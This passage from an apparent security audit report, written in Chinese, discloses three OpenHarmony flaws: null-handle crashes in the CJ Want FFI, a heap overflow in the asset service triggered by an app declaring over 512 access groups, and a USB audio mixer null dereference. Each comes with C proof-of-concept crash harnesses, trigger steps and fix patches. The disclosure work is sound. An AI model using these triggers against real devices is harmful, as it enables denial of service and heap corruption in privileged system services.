    auto deleteParams = reinterpret_cast<DeleteParamsFn>(dlsym(h, "FFICJWantParamsDelete"));
    auto deleteParamsV2 = reinterpret_cast<DeleteParamsV2Fn>(dlsym(h, "FFICJWantParamsDeleteV2"));
    if (createElement == nullptr || createWant == nullptr || getInfo == nullptr ||
        getInfoV2 == nullptr || deleteWant == nullptr || deleteParams == nullptr || deleteParamsV2 == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    if (control) {
        void *element = createElement(const_cast<char *>(""), const_cast<char *>("com.example.test"),
            const_cast<char *>("MainAbility"), const_cast<char *>(""));
        if (element == nullptr) {
            fprintf(stderr, "[run] element creation failed\n");
            return 3;
        }
        CJWantParams p;
        (void)memset(&p, 0, sizeof(p));
        p.elementName = element;
        p.uri = const_cast<char *>("ohos://demo");
        p.action = const_cast<char *>("act.demo");
        p.wantType = const_cast<char *>("");
        p.parameters = const_cast<char *>("{}");
        void *want = createWant(p);
        fprintf(stderr, "[run] control created WantHandle=%p\n", want);
        if (want != nullptr) {
            CJWantParams *info = getInfo(want);
            fprintf(stderr, "[run] GetWantInfo returned %p uri=%s action=%s\n",
                static_cast<void *>(info), info ? info->uri : "(null)", info ? info->action : "(null)");
            if (info != nullptr) {
                deleteParams(info);
            }
            CJWantParamsV2 *infoV2 = getInfoV2(want);
            fprintf(stderr, "[run] GetWantInfoV2 returned %p uri=%s action=%s\n",
                static_cast<void *>(infoV2), infoV2 ? infoV2->uri : "(null)",
                infoV2 ? infoV2->action : "(null)");
            if (infoV2 != nullptr) {
                deleteParamsV2(infoV2);
            }
            deleteWant(want);
        }
        return 0;
    }

    fprintf(stderr, "[run] trigger FFICJWantGetWantInfo(nullptr)\n");
    fflush(stderr);
    CJWantParams *info = getInfo(nullptr);
    fprintf(stderr, "[run] returned %p\n", static_cast<void *>(info));
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/ability_cj_getwantinfo_null_handle/run.sh      # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/ability_cj_getwantinfo_null_handle/run_gdb.sh  # gdb：libcj_ability_ffi 0x2829c = cj_want_ffi.cpp:196']

### 4. 影响分析

**影响的代码模块**：foundation/ability/ability_runtime

**影响的功能模块**：foundation/ability/ability_runtime · frameworks/cj/ffi

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 9e413b4d2f52 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 FFICJWantGetWantInfo / FFICJWantGetWantInfoV2 入口增加 `if (want == nullptr) { TAG_LOGE(AAFwkTag::DEFAULT, "null want"); return nullptr; }`（补丁见 cases/ability_cj_getwantinfo_null_handle/patch.diff，镜像 patches/ability_cj_getwantinfo_null_handle.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp
+++ b/foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp
@@ -186,6 +186,10 @@
 
 CJWantParams* FFICJWantGetWantInfo(WantHandle want)
 {
+    if (want == nullptr) {
+        TAG_LOGE(AAFwkTag::DEFAULT, "null want");
+        return nullptr;
+    }
     CJWantParams* buffer = static_cast<CJWantParams*>(malloc(sizeof(CJWantParams)));
     if (buffer == nullptr) {
         TAG_LOGE(AAFwkTag::DEFAULT, "null buffer");
@@ -250,6 +254,10 @@
 
 CJWantParamsV2* FFICJWantGetWantInfoV2(WantHandle want)
 {
+    if (want == nullptr) {
+        TAG_LOGE(AAFwkTag::DEFAULT, "null want");
+        return nullptr;
+    }
     CJWantParamsV2* buffer = static_cast<CJWantParamsV2*>(malloc(sizeof(CJWantParamsV2)));
     if (buffer == nullptr) {
         TAG_LOGE(AAFwkTag::DEFAULT, "null buffer");

```

---

## ability-cj-want-null-element

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime |
| 源码文件 | foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp:132-149（FFICJWantCreateWithWantInfo：L140 cast、L141 SetElement(*element) 无判空） |
| 关键行号 | [132, 174] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp:132-149（FFICJWantCreateWithWantInfo：L140 cast、L141 SetElement(*element) 无判空）` 关键行号 [132, 174]，摘自案例目录 `source_snippet.txt`）：

```c
    return result;
}

// Attention: The function does not handle entities.
WantHandle FFICJWantCreateWithWantInfo(CJWantParams params)
{
    Want* want = new (std::nothrow) Want();
    if (want == nullptr) {
        TAG_LOGE(AAFwkTag::DEFAULT, "null want");
        return nullptr;
    }

    auto element = reinterpret_cast<ElementName*>(params.elementName);
    want->SetElement(*element);
    want->SetFlags(params.flags);
    want->SetUri(params.uri);
    want->SetAction(params.action);
    want->SetType(params.wantType);
    want->SetParams(OHOS::AAFwk::WantParamWrapper::ParseWantParamsWithBrackets(params.parameters));

    return want;
}

WantHandle FFICJWantCreateWithWantInfoV2(CJWantParamsV2 params)
{
    Want* want = new (std::nothrow) Want();

```

### 2. 漏洞详细描述

FFICJWantCreateWithWantInfo 取得 CJWantParams 后未检查 elementName：L140 `auto element = reinterpret_cast<ElementName*>(params.elementName);`、L141 `want->SetElement(*element);`；elementName=NULL 时解引用空 ElementName，在 std::string 拷贝构造（libc++）内 SIGSEGV（真库 gdb 崩溃 PC 在 libc++.so，栈返回地址落 libcj_ability_ffi 0x27ac9 = cj_want_ffi.cpp:142，libwant 0x86c9d = ElementName::GetBundleNameRef）。V2（L151-160）同形。传入零初始化 CJWantParams（uri/action/wantType/parameters 为空串、elementName=NULL）即可触发；对照使用 FFICJElementNameCreateWithContent 构造的合法句柄正常返回 WantHandle。

**触发条件**：调用 FFICJWantCreateWithWantInfo 传入 CJWantParams{elementName=nullptr, flags=0, uri="", action="", entities=nullptr, wantType="", parameters="{}"}（零初始化后填合法空串）；对照：elementName 由 FFICJElementNameCreateWithContent("", "com.example.test", "MainAbility", "") 创建有效句柄。

**影响路径**：FFICJWantCreateWithWantInfo（L132）/ FFICJWantCreateWithWantInfoV2（L151）（CJ_EXPORT，libcj_ability_ffi.z.so 导出）

### 3. PoC 源代码

```c
/* Real-library client for ability_runtime CJ Want FFI null ElementName deref.
 *
 * Target: real out/x86_64_virt/ability/ability_runtime/libcj_ability_ffi.z.so
 * Functions:
 *   FFICJElementNameCreateWithContent(deviceId,bundleName,abilityName,moduleName)
 *   FFICJWantCreateWithWantInfo(CJWantParams params) -> WantHandle
 *
 * CJWantParams.elementName is cast to AppExecFwk::ElementName* and dereferenced
 * (`want->SetElement(*element)`) without a null check.  A zero elementName
 * handle crashes the calling process.
 *
 *   ./client <lib> control  -> valid ElementName handle
 *   ./client <lib> trigger  -> elementName = nullptr
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CJWantParams {
    void *elementName;
    uint32_t flags;
    char *uri;
    char *action;
    void *entities;
    char *wantType;
    char *parameters;
};

using CreateElementFn = void *(*)(char *, char *, char *, char *);
using CreateWantFn = void *(*)(CJWantParams);
using DeleteElementFn = void (*)(void *);
using DeleteWantFn = void (*)(void *);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto create_element = reinterpret_cast<CreateElementFn>(dlsym(h, "FFICJElementNameCreateWithContent"));
    auto create_want = reinterpret_cast<CreateWantFn>(dlsym(h, "FFICJWantCreateWithWantInfo"));
    auto delete_element = reinterpret_cast<DeleteElementFn>(dlsym(h, "FFICJElementNameDelete"));
    auto delete_want = reinterpret_cast<DeleteWantFn>(dlsym(h, "FFICJWantDelete"));
    if (create_element == nullptr || create_want == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    void *element = nullptr;
    if (control) {
        element = create_element(
            const_cast<char *>(""), const_cast<char *>("com.example.test"),
            const_cast<char *>("MainAbility"), const_cast<char *>(""));
        fprintf(stderr, "[run] control valid ElementName handle=%p\n", element);
        if (element == nullptr) {
            fprintf(stderr, "[run] element creation failed\n");
            return 3;
        }
    }

    CJWantParams params;
    (void)memset(&params, 0, sizeof(params));
    params.elementName = element;
    params.uri = const_cast<char *>("");
    params.action = const_cast<char *>("");
    params.wantType = const_cast<char *>("");
    params.parameters = const_cast<char *>("{}");
    fprintf(stderr, "[run] %s FFICJWantCreateWithWantInfo elementName=%p\n",
        control ? "control" : "trigger", params.elementName);
    fflush(stderr);

    void *want = create_want(params);
    fprintf(stderr, "[run] FFICJWantCreateWithWantInfo returned %p\n", want);
    fflush(stderr);
    if (want != nullptr && delete_want != nullptr) {
        delete_want(want);
    }
    if (element != nullptr && delete_element != nullptr) {
        delete_element(element);
    }
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/ability_cj_want_null_element/run.sh          # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/ability_cj_want_null_element/run_gdb.sh      # gdb：libcj_ability_ffi 0x27ac9 = cj_want_ffi.cpp:142']

### 4. 影响分析

**影响的代码模块**：foundation/ability/ability_runtime

**影响的功能模块**：foundation/ability/ability_runtime · frameworks/cj/ffi

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 9e413b4d2f52 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 FFICJWantCreateWithWantInfo 与 FFICJWantCreateWithWantInfoV2 分配 Want 前检查 `if (params.elementName == nullptr) { TAG_LOGE(AAFwkTag::DEFAULT, "null elementName"); return nullptr; }`（或提供可空 ElementName 语义，不 dereference 空句柄）。补丁见 cases/ability_cj_want_null_element/patch.diff（镜像 patches/ability_cj_want_null_element.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp
+++ b/foundation/ability/ability_runtime/frameworks/cj/ffi/cj_want_ffi.cpp
@@ -131,6 +131,10 @@
 // Attention: The function does not handle entities.
 WantHandle FFICJWantCreateWithWantInfo(CJWantParams params)
 {
+    if (params.elementName == nullptr) {
+        TAG_LOGE(AAFwkTag::DEFAULT, "null elementName");
+        return nullptr;
+    }
     Want* want = new (std::nothrow) Want();
     if (want == nullptr) {
         TAG_LOGE(AAFwkTag::DEFAULT, "null want");
@@ -150,6 +154,10 @@
 
 WantHandle FFICJWantCreateWithWantInfoV2(CJWantParamsV2 params)
 {
+    if (params.elementName == nullptr) {
+        TAG_LOGE(AAFwkTag::DEFAULT, "null elementName");
+        return nullptr;
+    }
     Want* want = new (std::nothrow) Want();
     if (want == nullptr) {
         TAG_LOGE(AAFwkTag::DEFAULT, "null want");

```

---

## asset_group_ids_overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/security/asset |
| 源码文件 | base/security/asset/services/asset/os_dependency/src/bms_wrapper.cpp:213-228（ProcessGroupIds：无容量检查，L217-220 memcpy_s、L223 写 blob[i].size） |
| 关键行号 | [213, 228] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-787, CWE-125 |

> 源码片段（`base/security/asset/services/asset/os_dependency/src/bms_wrapper.cpp:213-228（ProcessGroupIds：无容量检查，L217-220 memcpy_s、L223 写 blob[i].size）` 关键行号 [213, 228]，摘自案例目录 `source_snippet.txt`）：

```c

int32_t ProcessGroupIds(AssetGroupInfo &assetGroupInfo, MutAssetBlobArrayChangeable *groupIds)
{
    size_t i = 0;
    for (const std::string &groupId : assetGroupInfo.assetAccessGroups) {
        if (memcpy_s(groupIds->blob[i].data, groupIds->blob[i].size,
            groupId.c_str(), groupId.size()) != EOK) {
            LOGE("[FATAL]The grooupId buffer is too small. Expect size: %{public}zu, actual size: %{public}u",
                groupId.size(), groupIds->blob[i].size);
            return ASSET_OUT_OF_MEMORY;
        }
        groupIds->blob[i].size = groupId.size();
        i++;
    }
    groupIds->size = i;
    return ASSET_SUCCESS;
}

int32_t ProcessDeveloperId(AssetGroupInfo &assetGroupInfo, Asset_Blob *developerId)
{
    if (developerId->data == nullptr || developerId->size == 0) {
        return ASSET_BMS_ERROR;
    }

```

### 2. 漏洞详细描述

ProcessGroupIds（L213-228）遍历 assetGroupInfo.assetAccessGroups，以递增 i 索引 groupIds->blob[i]，从未检查 i 是否超过调用方给的容量 groupIds->size。Rust 侧 construct_group_calling_infos（lib.rs:378-390）预分配 512 个 MutAssetBlob（每项 data 指向 128B Vec）并把数组长度 512 作为 groupIds->size；而 assetGroupInfo.assetAccessGroups 来自 BMS 对调用方 uid 对应 HAP 的 GetAssetGroupsInfo，直接返回 profile 中的 assetAccessGroups 向量，解析仅受 MAX_JSON_ARRAY_LENGTH=2048 限制。恶意应用声明 600（或最多 2048）个组时，i=512 起 `groupIds->blob[i].data/size` 越过 8192B 堆块：ASan 实测 heap-buffer-overflow READ；若无 ASan，越界读出的 data/size 会作为 memcpy_s 目标，随后 L223 `groupIds->blob[i].size = groupId.size()` 形成越界写，在特权 asset_service 进程造成堆破坏/崩溃。上游 7ca53ef3 在 L216 增加 `capacity = groupIds->size; if (i >= capacity) return ASSET_OUT_OF_MEMORY;`，并定义 ASSET_MAX_GROUP_ID_COUNT/MAX_GROUP_ID_COUNT=512 保持两端一致。

**触发条件**：应用 HAP 的 app profile 声明 assetAccessGroups 数组长度 >512（如 600，最大 2048）；应用被安装后，asset_service 的 on_extension("RssSaExtension") 预加载路径以该应用 uid 触发 on_preload_extension → construct_group_calling_infos（512 项缓冲）→ GetCallingHapGroups → ProcessGroupIds 越界索引 blob[512..]。需要触发 asset 预加载扩展（应用启动/预加载链路），未做设备端到端安装+预加载验证。

**影响路径**：HAP app.assetAccessGroups（application_info.cpp:1518-1519 解析）→ BMS GetAssetGroupsInfo（bundle_data_mgr.cpp:4803-4824 返回全部组）→ asset_service AssetAbility::on_extension("RssSaExtension") → on_preload_extension（services/asset/core_service/src/lib.rs:421-447）→ construct_group_calling_infos（lib.rs:378-407，分配 512 项）→ FFI GetCallingHapGroups → ProcessGroupIds（L213-228）

### 3. PoC 源代码

```c
/* Equivalent ASan harness for the asset ProcessGroupIds capacity-check omission
 * (CWE-787 / CWE-125; heap OOB access in the asset_service SA while copying the
 * caller HAP's assetAccessGroups).
 *
 * Case: asset_group_ids_overflow
 * Defect: base/security/asset/services/asset/os_dependency/src/bms_wrapper.cpp
 *   (本地 2026-12-10 01:21 快照，修复前)
 *   - L213-228 ProcessGroupIds iterates assetGroupInfo.assetAccessGroups and indexes
 *     groupIds->blob[i] without comparing i against the capacity carried in
 *     groupIds->size.
 *   - Rust caller construct_group_calling_infos (services/asset/core_service/src/lib.rs:378-390)
 *     pre-allocates only 512 MutAssetBlob entries and passes size=512; BMS returns the
 *     HAP's assetAccessGroups (parsed from app profile; generic MAX_JSON_ARRAY_LENGTH=2048),
 *     so an app declaring >512 groups makes ProcessGroupIds read/write past the array.
 *
 * Upstream fix 7ca53ef3 (2026-12-12): `uint32_t capacity = groupIds->size; if (i >= capacity) return ...`
 * and MAX_GROUP_ID_COUNT in Rust; master 993336e4 contains it.
 *
 *   ./repro control   3 groups, capacity 512 -> ASSET_SUCCESS, groupIds.size=3
 *   ./repro trigger   600 groups, capacity 512 -> ASan heap-buffer-overflow at blob[512]
 */
#include "shim.h"

#include <array>
#include <string>
#include <vector>

#include "extracted.inc"

static constexpr uint32_t GROUP_CAPACITY = 512;
static constexpr size_t GROUP_BLOB_LEN = 128;

struct Fixture {
    std::vector<std::array<uint8_t, GROUP_BLOB_LEN>> buffers;
    std::vector<Asset_Blob> blobs;

    Fixture()
    {
        buffers.resize(GROUP_CAPACITY);
        blobs.resize(GROUP_CAPACITY);
        for (uint32_t i = 0; i < GROUP_CAPACITY; ++i) {
            blobs[i].size = static_cast<uint32_t>(GROUP_BLOB_LEN);
            blobs[i].data = buffers[i].data();
        }
    }
};

static int run_case(bool control)
{
    AssetGroupInfo info;
    const uint32_t groupCount = control ? 3 : 600; /* profile array may hold up to 2048 */
    for (uint32_t i = 0; i < groupCount; ++i) {
        info.assetAccessGroups.push_back("asset_group_" + std::to_string(i));
    }

    Fixture fixture;
    MutAssetBlobArrayChangeable groupIds {GROUP_CAPACITY, fixture.blobs.data()};
    fprintf(stderr, "[run] %s assetAccessGroups=%zu groupIds.capacity=%u\n",
        control ? "control" : "trigger", info.assetAccessGroups.size(), groupIds.size);
    fflush(stderr);

    int32_t ret = ProcessGroupIds(info, &groupIds);
    fprintf(stderr, "[run] ProcessGroupIds returned %d groupIds.size=%u\n", ret, groupIds.size);
    fflush(stderr);

    if (control) {
        bool ok = (ret == ASSET_SUCCESS && groupIds.size == groupCount);
        for (uint32_t i = 0; ok && i < groupIds.size; ++i) {
            ok = (fixture.blobs[i].size == info.assetAccessGroups[i].size()) &&
                (memcmp(fixture.blobs[i].data, info.assetAccessGroups[i].c_str(),
                    info.assetAccessGroups[i].size()) == 0);
        }
        fprintf(stderr, "[run] control %s\n", ok ? "PASS" : "FAIL");
        return ok ? 0 : 1;
    }
    return 0;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    return run_case(control);
}

```

**PoC 使用方法**：
['bash tools/harness/repro/asset_group_ids_overflow/build.sh          # trigger -> ASan heap-buffer-overflow READ at blob[512], exit 1', 'bash tools/harness/repro/asset_group_ids_overflow/build.sh control  # ASSET_SUCCESS, groupIds.size=3, exit 0']

### 4. 影响分析

**影响的代码模块**：base/security/asset

**影响的功能模块**：base/security/asset · services/asset/os_dependency/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 1 = 符号探测 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

与上游 7ca53ef3 一致：ProcessGroupIds 入口取 `uint32_t capacity = groupIds->size;`，每次访问 blob[i] 前检查 `if (i >= capacity) return ASSET_OUT_OF_MEMORY;`；同时在 bms_wrapper.h / Rust 侧统一定义一组共享常量（ASSET_MAX_GROUP_ID_COUNT / MAX_GROUP_ID_COUNT = 512），并校验 GetCallingHapGroups 入参非空。补丁见 cases/asset_group_ids_overflow/patch.diff（镜像 patches/asset_group_ids_overflow.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/base/security/asset/services/asset/os_dependency/src/bms_wrapper.cpp
+++ b/base/security/asset/services/asset/os_dependency/src/bms_wrapper.cpp
@@ -212,8 +212,17 @@
 
 int32_t ProcessGroupIds(AssetGroupInfo &assetGroupInfo, MutAssetBlobArrayChangeable *groupIds)
 {
+    // The caller pre-allocates the blob array and passes the capacity in groupIds->size;
+    // the group count returned by BMS is cross-process controlled data, so the capacity
+    // must be checked before each blob[i] access to avoid heap out-of-bounds writes.
+    uint32_t capacity = groupIds->size;
     size_t i = 0;
     for (const std::string &groupId : assetGroupInfo.assetAccessGroups) {
+        if (i >= capacity) {
+            LOGE("[FATAL]The group id count %{public}zu exceeds the buffer capacity %{public}u",
+                assetGroupInfo.assetAccessGroups.size(), capacity);
+            return ASSET_OUT_OF_MEMORY;
+        }
         if (memcpy_s(groupIds->blob[i].data, groupIds->blob[i].size,
             groupId.c_str(), groupId.size()) != EOK) {
             LOGE("[FATAL]The grooupId buffer is too small. Expect size: %{public}zu, actual size: %{public}u",

```

---

## audio-usb-mixer-buildunitctl-null-deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/hdf_core |
| 源码文件 | drivers/hdf_core/framework/model/audio/usb/src/audio_usb_mixer.c:1647-1659（UsbBuildMixerUnitCtlInitKcontrol） |
| 关键行号 | [1647, 1699] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`drivers/hdf_core/framework/model/audio/usb/src/audio_usb_mixer.c:1647-1659（UsbBuildMixerUnitCtlInitKcontrol）` 关键行号 [1647, 1699]，摘自案例目录 `source_snippet.txt`）：

```c
    hdrTem = (uintptr_t)(hdr + hdr[0]);
    return ctlTem > hdrTem;
}

static void UsbBuildMixerUnitCtlInitKcontrol(struct AudioKcontrol *kcontrol, struct UsbMixerElemInfo *mixElemInfo)
{
    kcontrol = &g_usbFeatureUnitCtl;
    kcontrol->name = (char *)OsalMemCalloc(KCTL_NAME_LEN);
    if (kcontrol->name == NULL) {
        AUDIO_DEVICE_LOG_ERR("OsalMemCalloc name is failed");
        OsalMemFree(mixElemInfo->privateData);
        OsalMemFree(mixElemInfo);
        return;
    }
    kcontrol->privateValue = (unsigned long)(uintptr_t)(void *)mixElemInfo;
    DListHeadInit(&kcontrol->list);
}

static void AudioUsbBuildMixerUnitCtl(struct UsbMixerBuild *state, struct uac_mixer_unit_descriptor *desc,
    struct MixerUnitCtlParam *mixCtlParam, int32_t unitId, struct UsbAudioTerm *usbAudioTerm)
{

```

### 2. 漏洞详细描述

UsbBuildMixerUnitCtlInitKcontrol 的形参是一级指针，函数体首句把形参重指向全局 g_usbFeatureUnitCtl 并初始化其 name/privateValue/list——调用方 kcontrol 仍是 NULL；下一行 AudioUsbCheckMappedName(map, kcontrol->name, ...) 解引用。同文件 AudioUsbFeatureCtlInit 用二级指针并让调用方复检（L1367/L1495），大小写对照可见是抄写时把 ** 降成 *。

**触发条件**：插入带 MIXER UNIT 描述符的 USB 音频设备 → 枚举 → HDF 音频驱动建卡 → AudioUsbMixerControls → AudioUsbParseUnit → AudioUsbBuildMixerUnitCtl → UsbBuildMixerUnitCtlInitKcontrol(kcontrol=NULL, ...) → L1699 kcontrol->name 解引用。路径上无提前返回（map==NULL 直达，见 L1673 条件）。

**影响路径**：AudioUsbCreateMixer（audio_usb_codec_ops.c:34）→ AudioUsbMixerControls → AudioUsbParseUnit → AudioUsbBuildMixerUnitCtl

### 3. PoC 源代码

```c
/* Reproduction driver for audio_usb_mixer AudioUsbBuildMixerUnitCtl null deref.
 *
 * Case: audio_usb_mixer_buildunitctl_null_deref
 * Defect: drivers/hdf_core/framework/model/audio/usb/src/audio_usb_mixer.c
 *   L1647 UsbBuildMixerUnitCtlInitKcontrol(struct AudioKcontrol *kcontrol, ...)
 *   L1649     kcontrol = &g_usbFeatureUnitCtl;      // only the local copy
 *   L1698 UsbBuildMixerUnitCtlInitKcontrol(kcontrol, mixElemInfo);  // kcontrol still NULL
 *   L1699 len = AudioUsbCheckMappedName(map, kcontrol->name, ...);  // NULL deref
 *
 * Same as tools/harness/repro/audio_usb_mixer/harness.c (extracted.inc = L1647-1659
 * and L1661-1714 copied verbatim; see build.sh, compiled with -O0 on purpose).
 */
/* Equivalent ASan harness for audio_usb_mixer.c AudioUsbBuildMixerUnitCtl.
 *
 * Defect (CWE-476): UsbBuildMixerUnitCtlInitKcontrol takes struct AudioKcontrol *
 * by value and does  kcontrol = &g_usbFeatureUnitCtl;  — the caller's
 * AudioKcontrol *kcontrol (initialised to NULL) is never updated. Back in
 * AudioUsbBuildMixerUnitCtl the very next statement dereferences it:
 *     len = AudioUsbCheckMappedName(map, kcontrol->name, KCTL_NAME_LEN);
 * (L1699 in audio_usb_mixer.c). Sibling function AudioUsbFeatureCtlInit does it
 * correctly with a double pointer (L1367) and the caller re-checks
 * kcontrol == NULL (L1495).
 *
 *   ./build.sh            trigger -> SEGV at kcontrol->name (NULL), extracted.inc:54
 *   ./build.sh control    call the init helper directly and print the caller's pointer
 */
#include "shim.h"

static struct AudioKcontrol g_usbFeatureUnitCtl;   /* same file:1286 (static) */

#include "extracted.inc"

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);

    if (control) {
        /* control: show the by-value helper cannot update the caller's pointer */
        struct UsbMixerElemInfo info;
        memset(&info, 0, sizeof(info));
        struct AudioKcontrol *k = NULL;
        fprintf(stderr, "[run] control: k before = %p\n", (void *)k);
        UsbBuildMixerUnitCtlInitKcontrol(k, &info);
        fprintf(stderr, "[run] control: k after helper = %p (still NULL)\n", (void *)k);
        fprintf(stderr, "[run] control: done\n");
        return 0;
    }

    struct UsbMixerBuild state;
    memset(&state, 0, sizeof(state));
    struct UsbMixerInterface mixer;
    memset(&mixer, 0, sizeof(mixer));
    state.mixer = &mixer;
    struct AudioCard card;
    memset(&card, 0, sizeof(card));
    static struct AudioUsbDriver driver;
    memset(&driver, 0, sizeof(driver));
    driver.audioCard = &card;
    state.audioUsbDriver = &driver;

    struct MixerUnitCtlParam param;
    param.numOuts = 1;
    param.itemChannels = 2;

    struct uac_mixer_unit_descriptor *desc = NULL;

    fprintf(stderr, "[run] AudioUsbBuildMixerUnitCtl numOuts=%d itemChannels=%d\n",
            param.numOuts, param.itemChannels);
    fflush(stderr);
    AudioUsbBuildMixerUnitCtl(&state, desc, &param, /*unitId*/ 1, /*usbAudioTerm*/ NULL);
    fprintf(stderr, "[run] returned\n");
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/audio_usb_mixer/build.sh          # trigger -> ASan SEGV at kcontrol->name', 'bash tools/harness/repro/audio_usb_mixer/build.sh control  # helper leaves caller pointer NULL']

### 4. 影响分析

**影响的代码模块**：drivers/hdf_core

**影响的功能模块**：drivers/hdf_core · framework/model/audio/usb/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 c5b2c04a7303 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

UsbBuildMixerUnitCtlInitKcontrol 的形参改为二级指针 struct AudioKcontrol **kcontrol，调用处传 &kcontrol（同文件 AudioUsbFeatureCtlInit 的写法），并在调用后复检 kcontrol == NULL。见 cases/audio_usb_mixer_buildunitctl_null_deref/patch.diff（镜像 patches/audio_usb_mixer_buildunitctl_null_deref.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/drivers/hdf_core/framework/model/audio/usb/src/audio_usb_mixer.c
+++ b/drivers/hdf_core/framework/model/audio/usb/src/audio_usb_mixer.c
@@ -1644,18 +1644,18 @@
     return ctlTem > hdrTem;
 }
 
